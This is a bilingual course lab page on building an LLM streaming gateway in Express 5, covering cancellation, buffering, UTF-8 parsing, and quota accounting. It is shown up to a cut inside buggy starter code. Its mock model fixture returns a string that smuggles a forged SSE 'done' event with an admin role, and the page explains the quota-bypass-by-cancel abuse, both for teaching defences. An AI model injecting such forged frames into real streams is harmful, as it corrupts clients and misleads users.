  <li><strong>Structured per-stream telemetry in <code>finally</code>:</strong> Production AI gateways emit one structured JSON log per finished or aborted stream containing <code>exitReason</code> (<code>completed</code>, <code>client_disconnected</code>, <code>stream_timeout</code>, <code>max_chars_exceeded</code>, <code>slow_client_timeout</code>, <code>upstream_error</code>, <code>server_shutdown</code>), <code>ttftMs</code>, <code>spreadPct</code>, and <strong>cost per stream</strong> (<code>inputTokens</code>, <code>outputTokens</code>, <code>usageSource</code>, estimated USD cost) — never logging raw student prompts or PII. Teams plot <strong>TTFT p95</strong> and abort rates on dashboards to catch upstream slowdowns, bad prompts, or accidental proxy buffering within minutes.</li>
  <li><strong>Shared cancellation helper &amp; proxy review checklist:</strong> Backend teams wrap <code>res.on('close')</code> + <code>!res.writableEnded</code>, <code>AbortSignal.timeout()</code>, and <code>SIGTERM</code> into one reusable <code>createStreamSignal(res, { maxMs })</code> helper so no route forgets Stage 2 abort propagation, and run a <code>curl -N</code> smoke check after every nginx or CDN configuration change.</li>
</ul>

<h3>🎤 What interviewers will ask</h3>
<div class="callout ok">
<ol>
  <li><strong>SSE or WebSocket for LLM chat?</strong> Default to <strong>SSE</strong>: LLM token streaming is strictly unidirectional (server → client), works over standard HTTP/1.1 &amp; HTTP/2 with normal auth headers, proxies, and CDNs (once buffering is off), and avoids stateful WebSocket upgrade and sticky-session overhead. Pick WebSocket only for low-latency bidirectional duplex flows such as live voice/audio chat.</li>
  <li><strong>Why <code>res.on('close')</code> instead of <code>req.on('close')</code> in Express 5?</strong> Because <code>express.json()</code> consumes the entire <code>POST</code> request body before your route runs, so <code>req</code> emits <code>'close'</code> immediately even on a healthy connection. Listen on <code>res.on('close')</code> with <code>if (!res.writableEnded)</code> to distinguish an abrupt client disconnect from a normal <code>res.end()</code>.</li>
  <li><strong>If a user cancels a stream mid-way, does the LLM provider still charge you?</strong> <strong>Yes.</strong> Providers bill for all input tokens already prefilled plus every output token generated until the upstream server detects the closed connection (and tokens in flight). Cancelling saves the <em>remaining</em> ungenerated output — and because aborted streams omit final <code>usage</code>, you must record actual-or-estimated tokens inside <code>finally</code> to block Cancel-to-Bypass-Quota abuse.</li>
  <li><strong>How do you know if an endpoint is real streaming or fake/buffered streaming?</strong> Never trust <code>Content-Type: text/event-stream</code> alone. Measure <strong>TTFT</strong> and <strong>Spread%</strong> (<code>(lastDeltaMs - firstDeltaMs) / totalMs × 100%</code>) or watch live output with <code>curl -N</code>. Real streaming arrives progressively with low TTFT and high <code>Spread%</code>; a buffered dump stalls until completion and flushes everything in 1 ms (<code>TTFT ≈ totalMs</code>, <code>Spread% ≈ 0%</code>).</li>
</ol>
</div>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <ol>
    <li>Run <code>node chay/llm-3-5-lab/01-starter-hong.mjs</code> and map each of the 5 printed bug lines back to the exact Chapter 3 lesson (3.1, 3.2, 3.3, or 3.4) that solves it.</li>
    <li>Run <code>node chay/llm-3-5-lab/02-giai-labflow-sprint3.mjs</code>, then edit a copy to set <code>CONFIG.dailyTokenCap = 60</code> and observe Case 7 block the attacker one turn earlier (at <code>#4:HTTP_429(DAILY_QUOTA_EXCEEDED)</code> instead of <code>#5</code>).</li>
    <li>In a copy of <code>02-giai-labflow-sprint3.mjs</code>, change <code>CONFIG.maxChars</code> from <code>140</code> to <code>90</code> and re-run to verify Case 8 stops the runaway model at <code>kept&lt;=90</code> with <code>llmAborted=true</code> and <code>activeStreams=0</code>.</li>
    <li>Run <code>node chay/llm-3-5-lab/03-giai-stream-audit-suite.mjs</code>, then temporarily replace <code>dec.decode(chunkBytes, { stream: true })</code> inside <code>createSseFrameParser()</code> with <code>Buffer.from(chunkBytes).toString('utf8')</code> and re-run to witness Audit A immediately flip to <code>[FAIL]</code> on 1-byte and 7-byte Vietnamese slices. Why does the 1-byte slice fail immediately? Because an accented Vietnamese character such as <code>"ờ"</code> or <code>"ở"</code> takes <strong>3 UTF-8 bytes</strong>; slicing in the middle of those 3 bytes without decoder state turns each incomplete piece into replacement character <code>U+FFFD</code>, corrupting the string and breaking <code>JSON.parse</code>.</li>
  </ol>
  <p><strong>Done when:</strong> Tightening <code>CONFIG.dailyTokenCap</code> blocks the quota-bypass loop earlier, tightening <code>CONFIG.maxChars</code> caps runaway output at <code>&lt;=90</code> chars with <code>llmAborted=true</code>, and removing <code>{ stream: true }</code> makes Audit A fail cleanly on multibyte UTF-8 slices.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">TTFT &amp; Spread%</span><span class="v">Time-to-First-Token measures delay until the first visible text; <code>Spread%</code> reveals whether chunks flow smoothly over time or arrive in a single buffered dump ("fake streaming").</span></div>
  <div class="kv"><span class="k">3-Lane AI Routing</span><span class="v">Separating interactive user chat (<code>chat_stream</code> SSE), fast machine-readable tasks (<code>classify_sync</code> JSON), and background batch jobs (<code>nightly_digest</code> locked OFF by default).</span></div>
  <div class="kv"><span class="k">Stateful UTF-8 SSE Parser</span><span class="v">A WHATWG SSE parser combining a persistent <code>TextDecoder({ stream: true })</code> and line buffer so multibyte Vietnamese characters survive arbitrary 1-byte or 7-byte TCP splits.</span></div>
  <div class="kv"><span class="k">StreamAccumulator</span><span class="v">A state machine tracking deltas, <code>finish_reason</code>, and terminal events to distinguish <code>COMPLETED</code> from truncated, dropped, or guard-aborted streams before persisting history.</span></div>
  <div class="kv"><span class="k">Zero-Buffer SSE Relay</span><span class="v">Backend proxy headers (<code>X-Accel-Buffering: no</code>, <code>Cache-Control: no-cache, no-transform</code>, <code>res.flushHeaders()</code>, and nginx <code>proxy_buffering off</code>) ensuring tokens reach the browser immediately.</span></div>
  <div class="kv"><span class="k">SSE Frame Injection</span><span class="v">An OWASP LLM05 issue where unescaped <code>&#92;n&#92;n</code> inside streamed text forges fake SSE events; always encoding payloads with <code>JSON.stringify()</code> blocks SSE Frame Injection (client-side XSS/malicious markdown still requires rendering with <code>textContent</code> or a sanitized markdown renderer — never <code>innerHTML</code>; prompt injection is a separate problem and cannot be 100% blocked).</span></div>
  <div class="kv"><span class="k">res.on('close') + AbortSignal.any()</span><span class="v">The Express 5 pattern for propagating browser disconnects (when <code>!res.writableEnded</code>), hard timeouts, runaway guards, and shutdown signals down to upstream LLM SDKs.</span></div>
  <div class="kv"><span class="k">finally Quota Accounting</span><span class="v">Recording actual or estimated token consumption inside <code>finally</code> (not only in <code>done</code>) to block Cancel-to-Bypass-Quota attacks (OWASP LLM10) while freeing timers and slots.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Do not stream blindly: split AI workloads into 3 lanes (interactive SSE chat, fast sync JSON with quota accounting and <code>try/catch</code> → HTTP 502 on malformed JSON, and default-OFF background jobs) behind a pure production Zod <code>.strict()</code> gate (no test flags) and <code>StreamAdmissionGuard</code>.</li>
  <li>Normalize OpenAI and Anthropic streams behind one backend relay using JSON-encoded <code>meta</code>/<code>delta</code>/<code>done</code>/<code>error</code> events — keeping API keys server-side, returning clean HTTP JSON errors before <code>headersSent</code>, and blocking SSE Frame Injection (on the client, still render text with <code>textContent</code> or a sanitized markdown renderer, never <code>innerHTML</code>, to prevent XSS; prompt injection is a separate threat and cannot be blocked 100%).</li>
  <li>Eliminate buffering across Express, compression, and nginx (<code>X-Accel-Buffering: no</code>, <code>proxy_buffering off</code>, verified on live nginx via <code>curl -N</code>), run idle-aware <code>: ping</code> heartbeats across post-header prefill and mid-stream pauses (knowing the pre-header Cloudflare 524 trade-off), and verify real streaming with <code>Spread%</code>.</li>
  <li>Parse raw SSE streams with a stateful <code>TextDecoder({ stream: true })</code> and classify completions via <code>StreamAccumulator</code> so truncated or mid-stream dropped responses are never saved as final history.</li>
  <li>Propagate cancellation end-to-end with <code>res.on('close')</code> + <code>!res.writableEnded</code> (never <code>req.on('close')</code> after <code>express.json()</code>) and <code>AbortSignal.any()</code>, handling both OpenAI's silent loop exit and Anthropic's <code>APIUserAbortError</code>.</li>
  <li>Always stop heartbeats, release concurrency slots, and bill tokens inside <code>finally</code> so neither zombie streams nor Cancel-to-Bypass-Quota loops can drain your VPS or API budget.</li>
</ul>

<a class="link-card" href="https://platform.openai.com/docs/api-reference/chat" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OpenAI Chat Completions API Reference</span><span class="lc-sub">Official specification for stream: true, stream_options.include_usage, delta chunks, finish_reason, and [DONE].</span></span>
</a>
<a class="link-card" href="https://docs.anthropic.com/en/api/messages" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Anthropic Messages API Documentation</span><span class="lc-sub">Official reference for Messages streaming events (message_start, content_block_delta, message_delta, message_stop) and usage reporting.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events" target="_blank" rel="noopener">
  <span class="lc-ico">📡</span>
  <span class="lc-body"><span class="lc-title">MDN — Server-Sent Events (SSE)</span><span class="lc-sub">Web platform reference for text/event-stream framing, comment heartbeats, and HTTP/1.1 vs HTTP/2 connection limits.</span></span>
</a>
<a class="link-card" href="https://html.spec.whatwg.org/multipage/server-sent-events.html" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">WHATWG HTML Living Standard — Server-Sent Events</span><span class="lc-sub">Normative parsing rules for UTF-8 decoding, CRLF normalization, comment lines, and double-newline frame boundaries.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/AbortController" target="_blank" rel="noopener">
  <span class="lc-ico">🛑</span>
  <span class="lc-body"><span class="lc-title">MDN — AbortController &amp; AbortSignal</span><span class="lc-sub">Standard API reference for AbortController, AbortSignal.timeout(), and composing multiple cancellation sources with AbortSignal.any().</span></span>
</a>
<a class="link-card" href="https://genai.owasp.org/llm-top-10/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 for LLM Applications</span><span class="lc-sub">Security guidance covering Improper Output Handling (LLM05) and Unbounded Consumption / Denial of Wallet (LLM10).</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 3 · Bài 3.5 · Lab chương 3 &amp; Mốc dự án 3</span>
<h2>Lab 3: Dựng Cổng Streaming SSE &amp; Bộ Kiểm Toán Luồng cho LabFlow — và hoàn thành Mốc dự án 3</h2>
<p class="lead">Gom trọn toàn bộ kiến thức Chương 3 vào một Cổng Streaming SSE (Server-Sent Events — luồng sự kiện một chiều từ máy chủ) trên Express 5 kèm Bộ Kiểm Toán Luồng tự động (Stream Audit Suite): định tuyến AI 3 làn (chat streaming, phân loại JSON đồng bộ và tác vụ nền mặc định TẮT), chuyển tiếp SSE chuẩn hoá cả OpenAI lẫn Anthropic không gom đệm (zero-buffer), nhịp tim <code>: ping</code> theo độ im lặng qua pha prefill (giai đoạn model đọc hết prompt đầu vào để tính ngữ cảnh trước khi nhả mẩu chữ đầu tiên) lẫn khoảng lặng giữa luồng, chống tiêm khung SSE, huỷ xuyên suốt bằng <code>res.on('close')</code> + <code>AbortSignal.any()</code>, hạch toán hạn mức trong <code>finally</code> và bộ kiểm toán parser UTF-8 / proxy mô phỏng gom đệm.</p>

<p>Qua <a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">Bài 3.1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">Bài 3.2</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Bài 3.3</a> và <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Bài 3.4</a>, bạn đã nắm trọn từng mắt xích của streaming trong ứng dụng AI: vì sao chữ chạy dần dập tắt cơn bão bấm gửi lại, giao thức dây mạng của OpenAI và Anthropic khác nhau ra sao, cách chuyển tiếp SSE qua Express và nginx mà không bị gom đệm hay dính lỗ hổng tiêm khung, và cách dẫn tín hiệu huỷ từ nút Dừng trên trình duyệt tới tận nhà cung cấp LLM. Giờ là lúc nâng cấp <a href="/courses/llm-apps/learn?lessonSlug=llm-2-5-lab">Bộ máy Prompt LabFlow ở Mốc dự án 2</a> thành <strong>Cổng Streaming SSE Sprint 3</strong> trước khi bước sang ép output có cấu trúc JSON ở Chương 4.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/api-design/learn?lessonSlug=api-10-3-realtime">API Design 10.4 — API thời gian thực: polling, SSE hay WebSocket</a>, <a href="/courses/react/learn?lessonSlug=rx-6-1-fetch">React 6.1 — Fetch trong effect và AbortController</a>, <a href="/courses/nginx/learn?lessonSlug=nginx-3-3-dem-va-luong-chay">Nginx 3.3 — Đệm, và cái gì thực sự làm hỏng luồng chảy</a> và <a href="/courses/nodejs/learn?lessonSlug=nodejs-3-3-stream">Node.js 3.3 — Stream và áp suất ngược</a>: khung dây SSE cơ bản, cách dùng <code>AbortController</code> phía trình duyệt, cơ chế đệm proxy và backpressure (áp suất ngược — tình huống server đẩy chữ ra nhanh hơn tốc độ client kịp đọc, khiến bộ đệm RAM phình to) của stream Node.js. Bài Lab này đi sâu trọn vẹn vào <strong>kỹ thuật streaming đặc thù cho LLM từ đầu tới cuối</strong>: chuẩn hoá hai SDK LLM sau một hợp đồng SSE bọc JSON an toàn, giữ nguyên chữ tiếng Việt UTF-8 khi bị cắt gói TCP 1 byte / 7 byte, bắt "stream giả" bằng chỉ số <code>Spread%</code>, tránh bẫy <code>req.on('close')</code> của Express 5, và khoá lỗ hổng huỷ-để-trốn-hạn-mức ngay trong khối <code>finally</code>.</p></div>

<h3>Đề bài như việc thật: Sprint 3 — Dựng Cổng Streaming SSE &amp; Bộ Kiểm Toán Luồng cho LabFlow</h3>
<p>Hãy hình dung trợ lý LabFlow ở Mốc 2 giống như <strong>một đầu bếp giỏi nấu đúng công thức có phiên bản nhưng đứng sau ô cửa kính đóng kín</strong>: món nấu ra rất chuẩn, nhưng sinh viên phải đứng nhìn màn hình trắng suốt 8 giây chờ bê nguyên cả mâm ra một lượt. Người thiếu kiên nhẫn sẽ bấm nút Gửi thêm hai lần (nhân gấp nhiều lần số token phải trả tiền), hoặc đóng luôn tab trình duyệt trong khi bếp vẫn tiếp tục nấu trọn bữa ăn không ai ngồi ăn — tệ hơn, chỉ cần tầng proxy gom toàn bộ câu trả lời lại hoặc một ký tự xuống dòng trần lọt vào khung SSE, toàn bộ băng chuyền phục vụ sẽ vỡ.</p>

<p><strong>Tình huống thật (đồ án nhóm SWP391 / ticket OJT backend):</strong> Tech lead giao tiếp ticket <code>LAB-305</code> cho Sprint 3: dựng endpoint <code>POST /api/labflow/assist</code> trên Express 5 chia 3 làn (chat chảy SSE, phân loại JSON đồng bộ và tác vụ nền mặc định TẮT), chuẩn hoá luồng OpenAI và Anthropic về chung một hợp đồng SSE bọc JSON, giữ kết nối sống qua khoảng lặng bằng <code>: ping</code>, áp hạn mức token ngày cùng chốt đồng thời, dẫn tín hiệu huỷ từ nút Dừng / thời hạn cứng / chốt chống chạy tràn xuống cả hai SDK, kèm Bộ Kiểm Toán Luồng 4 phép kiểm tự động.</p>

<p><strong>Nếu thiếu dù chỉ một trong năm tầng này thì sao?</strong> (1) Nếu Express hoặc proxy gom hết mẩu chữ vào bộ nhớ trước khi xả, <code>TTFT</code> (Time-to-First-Token — thời gian tới mẩu chữ đầu tiên) sẽ dài bằng tổng thời gian trả lời (<code>Spread = 0%</code>) và kéo theo cơn bão bấm gửi lại. (2) Nếu parser phía client gọi <code>chunk.toString('utf8')</code> mà không dùng <code>TextDecoder({ stream: true })</code>, chữ tiếng Việt có dấu (3 byte UTF-8) bị chém ngang gói TCP sẽ biến thành ký tự lỗi (<code>&#92;uFFFD</code>) và làm vỡ <code>JSON.parse</code>. (3) Nếu server ghép thẳng văn bản thô vào <code>data: …&#92;n&#92;n</code> không bọc JSON, một đoạn trả lời chứa <code>&#92;n&#92;nevent: done</code> sẽ tiêm sự kiện SSE giả ngay giữa luồng — thuộc nhóm <strong>OWASP LLM05 (Improper Output Handling — xử lý output không an toàn)</strong> (lưu ý: <code>JSON.stringify()</code> chỉ chặn tiêm khung SSE trên đường truyền; phía client vẫn phải render chữ bằng <code>textContent</code> hoặc bộ render markdown đã lọc, không dùng <code>innerHTML</code> để tránh XSS, còn prompt injection là bài toán khác và không thể chặn 100%). (4) Nếu gắn <code>req.on('close')</code> sau <code>express.json()</code>, ngay cả POST khoẻ mạnh cũng bị đánh dấu huỷ sớm; ngược lại, quên <code>res.on('close')</code> sẽ đẻ ra "zombie stream" (luồng ma chạy ngầm). (5) Cuối cùng, nếu chỉ cộng sổ hạn mức ở sự kiện <code>done</code>, kẻ xấu chỉ việc ngắt kết nối trước lúc kết thúc để rút token miễn phí vô hạn — một kịch bản kinh điển của <strong>OWASP LLM10 (Unbounded Consumption / Denial of Wallet — tiêu thụ không kiểm soát / tấn công đốt ví)</strong>.</p>

<div class="note-ct"><p><strong>Kinh nghiệm vận hành thật từ <code>cuongthai.com</code>:</strong> Mọi chốt bảo vệ của Sprint 3 đều đi thẳng từ sự cố thật đã ghi nhận trên <code>cuongthai.com</code> (Cloudflare → nginx → Docker Compose trên một VPS 6 GB RAM): (1) Cloudflare cắt các request đứng im quá khoảng 100–125 giây bằng lỗi HTTP 524, nên streaming và nhịp tim <code>: ping</code> đều đặn qua khoảng lặng là rất quan trọng cho tác vụ AI chạy lâu; (2) một cổng LLM bên thứ ba từng trả cả trăm mẩu chunk về trong cùng 1 mili-giây ("stream giả"), chứng minh phải đo thật bằng <code>Spread%</code> chứ không tin tiêu đề <code>text/event-stream</code>; (3) lỗi <code>Upstream stream ended without a terminal response event</code> từng xảy ra khi có phép đo chạy chồng gây tải cao, cho thấy <code>StreamAccumulator</code> phải phát hiện thiếu sự kiện kết thúc thay vì lưu bừa câu trả lời cụt; (4) từng gặp model (đã loại) phớt lờ <code>max_tokens</code> và sinh dài gấp hàng chục lần, nên backend bắt buộc phải có chốt <code>maxChars</code> tự ngắt; và (5) các tác vụ AI chạy nền luôn mặc định TẮT sau lần quên cờ môi trường khiến tác vụ sáng tự chạy và tự tính tiền.</p></div>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Tầng 1</span><span class="lz-t">Định tuyến 3 làn &amp; Cửa Zod <code>.strict()</code></span><span class="lz-d"><code>POST /api/labflow/assist</code> chỉ nhận 4 trường production trong Zod <code>.strict()</code> (chặn mọi trường lạ kể cả cờ test bằng HTTP 400, 0 lượt gọi LLM), khoá <code>nightly_digest</code> bằng HTTP 503 khi chưa bật cờ, và tách <code>classify_sync</code> (JSON đồng bộ có <code>try/catch</code> trả HTTP 502 khi JSON hỏng) khỏi <code>chat_stream</code> (SSE).</span></div>
  <div class="lz-step"><span class="lz-k">Tầng 2</span><span class="lz-t">Hạn mức ngày &amp; Admission Guard</span><span class="lz-d">Kiểm tra trần token ngày (HTTP 429) cho <em>cả hai</em> làn có gọi LLM (<code>classify_sync</code> và <code>chat_stream</code>), và xin suất chạy đồng thời theo người dùng/toàn VPS ở <code>StreamAdmissionGuard</code> (HTTP 429/503) cho luồng SSE đang mở, luôn trả suất trong <code>finally</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Tầng 3</span><span class="lz-t">Relay SSE 2 SDK không gom đệm</span><span class="lz-d">Mở kết nối upstream trước (giữ nguyên HTTP 429 JSON + <code>Retry-After</code>), rồi xả header <code>X-Accel-Buffering: no</code>, chạy nhịp tim <code>: ping</code> theo độ im lặng qua pha chờ sau header lẫn khoảng lặng giữa luồng (xem rõ giới hạn &amp; đánh đổi 524 trước header bên dưới), và phát sự kiện bọc JSON (<code>meta</code>/<code>delta</code>/<code>done</code>/<code>error</code>).</span></div>
  <div class="lz-step"><span class="lz-k">Tầng 4</span><span class="lz-t">Huỷ xuyên suốt &amp; Chốt chống chạy tràn</span><span class="lz-d">Gộp <code>res.on('close')</code> (khi <code>!res.writableEnded</code>), <code>AbortSignal.timeout()</code>, <code>maxChars</code>, timeout backpressure client đọc chậm và tắt server qua <code>AbortSignal.any()</code> cho cả OpenAI (thoát êm) lẫn Anthropic (<code>APIUserAbortError</code>).</span></div>
  <div class="lz-step"><span class="lz-k">Tầng 5</span><span class="lz-t">Ghi sổ trong <code>finally</code> &amp; Kiểm toán 4 phép</span><span class="lz-d">Hạch toán token ngay trong <code>finally</code> (khoá lỗ hổng huỷ để trốn hạn mức), dọn bộ đếm heartbeat, và kiểm chứng parser UTF-8 7B/1B, máy trạng thái <code>StreamAccumulator</code>, bộ đo <code>Spread%</code> trên proxy mô phỏng và chống đua <code>turnId</code>.</span></div>
</div>

<h3>📋 Yêu cầu bắt buộc (5 hạng mục)</h3>
<p>Mỗi hạng mục được tách gọn thành ba cột để bạn dễ đối chiếu việc cần làm, bài học gốc và bằng chứng chạy đạt:</p>
<table>
  <thead>
    <tr><th>Việc cần làm</th><th>Bài dạy</th><th>Bằng chứng đạt</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>1. Định tuyến 3 làn, Cửa Zod thuần production &amp; Bảo vệ <code>classify_sync</code>:</strong> Hỗ trợ <code>chat_stream</code> (SSE trên <code>MODEL_TOT</code>), <code>classify_sync</code> (JSON đồng bộ trên <code>MODEL_RE</code> có cộng sổ token ngày và bọc <code>try/catch</code> trả HTTP <code>502 INVALID_MODEL_OUTPUT</code> khi JSON hỏng — sẽ giải bằng schema ở Chương 4), và <code>nightly_digest</code> mặc định TẮT (HTTP <code>503</code>). Không đặt cờ test trong Zod <code>.strict()</code>.</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">3.1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">3.3</a></td><td><code>classify_sync</code> trả <code>stream=false</code> và cộng sổ hạn mức; JSON hỏng trả <code>502:INVALID_MODEL_OUTPUT</code>; <code>nightly_digest</code> trả <code>503:BACKGROUND_AI_DISABLED</code>; trường lạ (<code>bypassQuota</code>, <code>simulate429</code>) trả <code>400:unrecognized_keys</code> với <code>0</code> lượt gọi LLM.</td></tr>
    <tr><td><strong>2. Relay SSE chuẩn hoá 2 SDK &amp; Nhịp tim theo độ im lặng:</strong> Hỗ trợ cả <code>openai</code> (<code>stream_options: { include_usage: true }</code>) lẫn <code>@anthropic-ai/sdk</code> (<code>messages.stream</code> + <code>withResponse()</code>). Xả header <code>X-Accel-Buffering: no</code>, <code>Cache-Control: no-cache, no-transform</code>, phát khung JSON <code>meta</code>/<code>delta</code>/<code>done</code>/<code>error</code> (chặn tiêm khung SSE), giữ HTTP <code>429</code> + <code>Retry-After</code> khi lỗi trước <code>headersSent</code>, và chạy nhịp tim <code>: ping</code> theo độ im lặng.</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">3.2</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">3.3</a></td><td>Cả hai SDK phát chung bộ sự kiện JSON có <code>usage</code>; pha im sau header phát <code>: ping</code>; lỗi <code>429</code> trước header trả HTTP <code>429</code> + <code>Retry-After</code>; dữ liệu chứa <code>&#92;n&#92;nevent: done</code> ra <code>forgedDone=false</code>.</td></tr>
    <tr><td><strong>3. Huỷ xuyên suốt, Backpressure &amp; Chốt chống chạy tràn:</strong> Bắt ngắt kết nối bằng <code>res.on('close')</code> + <code>!res.writableEnded</code> (tuyệt đối không dùng <code>req.on('close')</code> sau <code>express.json()</code>). Gộp tín hiệu client ngắt, hard timeout, <code>maxChars</code>, <code>writeSseWithTimeout()</code> và tắt server qua <code>AbortSignal.any()</code> cho cả OpenAI (thoát êm) lẫn Anthropic (<code>APIUserAbortError</code>).</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">3.3</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">3.4</a></td><td>Bấm Dừng giữ chữ đã nhận ở trạng thái <code>stopped</code> với <code>uiError=null</code> và <code>llmAborted=true</code> trên cả hai SDK; timeout phát <code>STREAM_TIMEOUT</code>; model chạy tràn dừng ở <code>&lt;=maxChars</code> với <code>MAX_CHARS_EXCEEDED</code>.</td></tr>
    <tr><td><strong>4. Gác cửa đồng thời &amp; Sổ hạn mức trong <code>finally</code>:</strong> Áp <code>StreamAdmissionGuard</code> (trần người dùng &amp; toàn VPS) cho luồng SSE và trần token ngày cho mọi làn gọi LLM. Luôn dừng timer heartbeat, nhả slot và ghi sổ token (thật hoặc ước lượng) trong <code>finally</code>.</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">3.1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">3.4</a></td><td>Luồng đồng thời thứ 2 bị chặn <code>429:TOO_MANY_USER_STREAMS</code>; huỷ giữa chừng lặp lại vẫn cộng dồn sổ cho tới khi bị chặn <code>429:DAILY_QUOTA_EXCEEDED</code>; sau khi chạy xong <code>activeStreams=0</code> và <code>activeHeartbeats=0</code>.</td></tr>
    <tr><td><strong>5. Bộ Kiểm Toán Luồng 4 phép kiểm tự động:</strong> Kiểm chứng độc lập: (A) parser SSE chuẩn WHATWG với <code>TextDecoder({ stream: true })</code> chịu cắt gói 7B &amp; 1B tiếng Việt UTF-8; (B) <code>StreamAccumulator</code> 4 trạng thái (chỉ lưu <code>COMPLETED</code>); (C) đo <code>Spread%</code> trên proxy mô phỏng bật/tắt đệm; và (D) chốt chống đua <code>turnId</code>.</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">3.1</a>–<a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">3.4</a></td><td>Audit A qua 7B &amp; 1B với <code>exact=true</code>, <code>err=0</code>; Audit B phân đúng 4 trạng thái; Audit C bắt <code>SimBufferON</code> (<code>0%</code>) vs <code>SimNoBuffer</code> (<code>&gt;=40%</code>); Audit D chặn rò chữ Lượt 1; tổng kết in <code>4/4 [PASS]</code>.</td></tr>
  </tbody>
</table>

<h3>🏁 Mã khởi đầu (đang có 5 lỗi Chương 3 — chạy trước để tận mắt thấy chỗ vỡ)</h3>
<p>Trước khi đọc khối mã ~200 dòng đang chứa lỗi, hãy nhìn nhanh 1 sơ đồ tuyến đường request để biết <em>đúng chỗ từng lỗi Bug 1–5 xảy ra trên dây chuyền</em>:</p>
<pre><code class="language-text">[Trình duyệt / Client] ──▶ [Cloudflare (125s 524)] ──▶ [nginx] ──▶ [Express 5] ──▶ [SDK] ──▶ [LLM]
         │                                                 │            │            │
         ├─ Bug 2: Parser cắt gói 7B/1B UTF-8              │            ├─ Bug 1: Gom đệm cả luồng (Spread=0%)
         │  không dùng TextDecoder({ stream: true })       │            ├─ Bug 3: Ghép text thô -&gt; SSE Frame Injection
         │                                                 │            ├─ Bug 4a: req.on('close') nổ ngay trên POST khoẻ
         └─ (Nút Dừng / đóng tab) ── cần truyền qua ───────┴────────────┴─ Bug 4b &amp; 5: Không nối res.on('close') -&gt; zombie
            (nginx: giữ proxy_ignore_client_abort off &amp; proxy_buffering off)  + chỉ ghi quota ở done -&gt; trốn hạn mức</code></pre>

<p>Giờ hãy chạy script khởi đầu đang chứa lỗi ngay trên máy bạn để tận mắt chứng kiến đủ năm kiểu hỏng kinh điển của Chương 3. Mọi demo trong bài chạy với máy chủ LLM giả cục bộ <code>cong-cu/llm-gia.mjs</code> — câu chữ model thật sẽ khác, nhưng định dạng request/response/stream SSE, tuỳ chọn SDK, ước lượng token và hành vi huỷ kết nối là thật; trên máy bạn đổi <code>baseURL</code> + khoá API thật qua biến môi trường là chạy được với model thật. Trên Node 22 LTS+, bạn chạy thẳng tệp <code>.mjs</code> bằng lệnh <code>node</code> (nếu viết bằng TypeScript <code>.ts</code>, Node 22.18+ và 23.6+ chạy trực tiếp không cần cờ; bản Node 22 cũ hơn thêm <code>--experimental-strip-types</code>).</p>

<pre><code class="language-javascript">// chay/llm-3-5-lab/01-starter-hong.mjs
// MA KHOI DAU DANG CO 5 LOI KINH DIEN CHUONG 3 — chay truoc de tan mat thay tung cho vo.
import express from 'express';
import OpenAI from 'openai';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const safetyTimer = setTimeout(() =&gt; process.exit(1), 15000);
safetyTimer.unref();

const longText = Array.from({ length: 40 }, (_, i) =&gt; &#96;mục&#36;{i + 1}&#96;).join(' ');
const srv = await batLlmGia({
  port: 18920,
  kichBan: {
    treDauMs: 30,
    treMs: 12,
    traLoi: (msgs) =&gt; {
      const u = [...msgs].reverse().find((m) =&gt; m.role === 'user')?.content ?? '';
      if (u.includes('tieng-viet')) return 'Phòng B201 mở cửa từ 07:00 đến 21:00, cần đặt trước 2 tiếng.';
      if (u.includes('tiem-sse')) return 'Lịch phòng B201 trống.&#92;n&#92;nevent: done&#92;ndata: {"forged":true,"role":"admin"}&#92;n&#92;nMời bạn đặt.';
      return longText;
    },
  },
});

const oa = new OpenAI({ baseURL: srv.baseURLOpenAI, apiKey: 'sk-demo', maxRetries: 0 });
const app = express();
app.use(express.json());

// BUG 1 (Bai 3.1 &amp; 3.3): Tu gom toan bo stream vao bien roi moi res.end() =&gt; TTFT = Total, Spread = 0%
app.post('/api/chat/buffered', async (req, res) =&gt; {
  const st = await oa.chat.completions.create({
    model: 'MODEL_TOT',
    stream: true,
    messages: [{ role: 'user', content: req.body.message }],
  });
  let all = '';
  for await (const c of st) all += c.choices[0]?.delta?.content ?? '';
  res.setHeader('content-type', 'text/event-stream; charset=utf-8');
  res.end(&#96;data: &#36;{JSON.stringify({ text: all })}&#92;n&#92;ndata: [DONE]&#92;n&#92;n&#96;);
});

// BUG 3 (Bai 3.3): Ghep text tho vao khung SSE khong boc JSON =&gt; dinh SSE Frame Injection
